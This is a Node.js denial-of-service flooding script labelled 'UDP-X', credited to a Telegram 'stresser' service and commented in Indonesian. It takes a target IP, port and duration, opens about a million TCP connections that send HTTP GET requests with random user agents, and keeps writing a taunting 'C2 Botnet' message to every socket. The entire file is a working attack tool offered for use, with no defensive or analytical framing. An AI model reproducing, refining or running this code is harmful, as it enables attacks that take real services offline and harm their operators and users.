// Methods UDP-X Created By t.me/stevenstresser
// Jangan Dihapus Creditsnya, Yang Hapus Creditsnya Saya Sumpahi Jadi Yatim Karena Tidak Menghargai Creator/Pembuat Scriptnya
const net = require("net");
const fs = require("fs");

if (process.argv.length < 5) {
    console.log("Usage Command: node udp-x.js <ip_target> <port_target> <time>");
    process.exit(1);
}

const targetIp = process.argv[2];
const targetPort = parseInt(process.argv[3]);
const duration = parseInt(process.argv[4]) * 1000;
const startTime = Date.now();

const threads = 1000; 
const connectionsPerThread = 1000;
const interval = -1; 

let userAgents = [];
if (fs.existsSync("ua.txt")) {
    userAgents = fs.readFileSync("ua.txt", "utf8")
        .split("\n")
        .map(ua => ua.trim())
        .filter(ua => ua.length > 0);
}

if (userAgents.length === 0) {
    console.log("❌ Gagal Memuat Daftar User-Agent");
    process.exit(1);
}

console.log(`🔥 Starting UDP-X`);
console.log(`🚀 Target: ${targetIp}:${targetPort} | Duration: ${process.argv[4]}s | Threads: ${threads}`);
console.log(`📂 Loaded ${userAgents.length} User-Agents From ua.txt`);

function shuffle(array) {
    for (let i = array.length - 1; i > 0; i--) {
        const j = Math.floor(Math.random() * (i + 1));
        [array[i], array[j]] = [array[j], array[i]];
    }
}

function attack() {
    let connections = [];

    function createSocket() {
        if (Date.now() - startTime > duration) {
            connections.forEach(socket => socket.destroy());
            console.log(`⏹️ Attack Stopped.`);
            process.exit(0);
        }

        const socket = new net.Socket();
        const randomUA = userAgents[Math.floor(Math.random() * userAgents.length)];
        const request = `GET / HTTP/1.1\r\nHost: ${targetIp}\r\nUser-Agent: ${randomUA}\r\n\r\n`;

        socket.connect(targetPort, targetIp, () => {
            socket.write(request);
        });

        socket.on("error", () => {
            socket.destroy();
            process.nextTick(createSocket); 
        });

        connections.push(socket);
    }

    for (let i = 0; i < connectionsPerThread; i++) {
        createSocket();
    }

    setInterval(() => {
        shuffle(connections);
        connections.forEach(socket => {
            if (!socket.destroyed) {
                socket.write("管理员迪克, 管理员迪克 Hello Sir, StevenStresser C2 Botnet In Here!!!管理员迪克, 管理员迪克"); 
            }
        });
    }, interval);
}

for (let i = 0; i < threads; i++) {
    attack();
}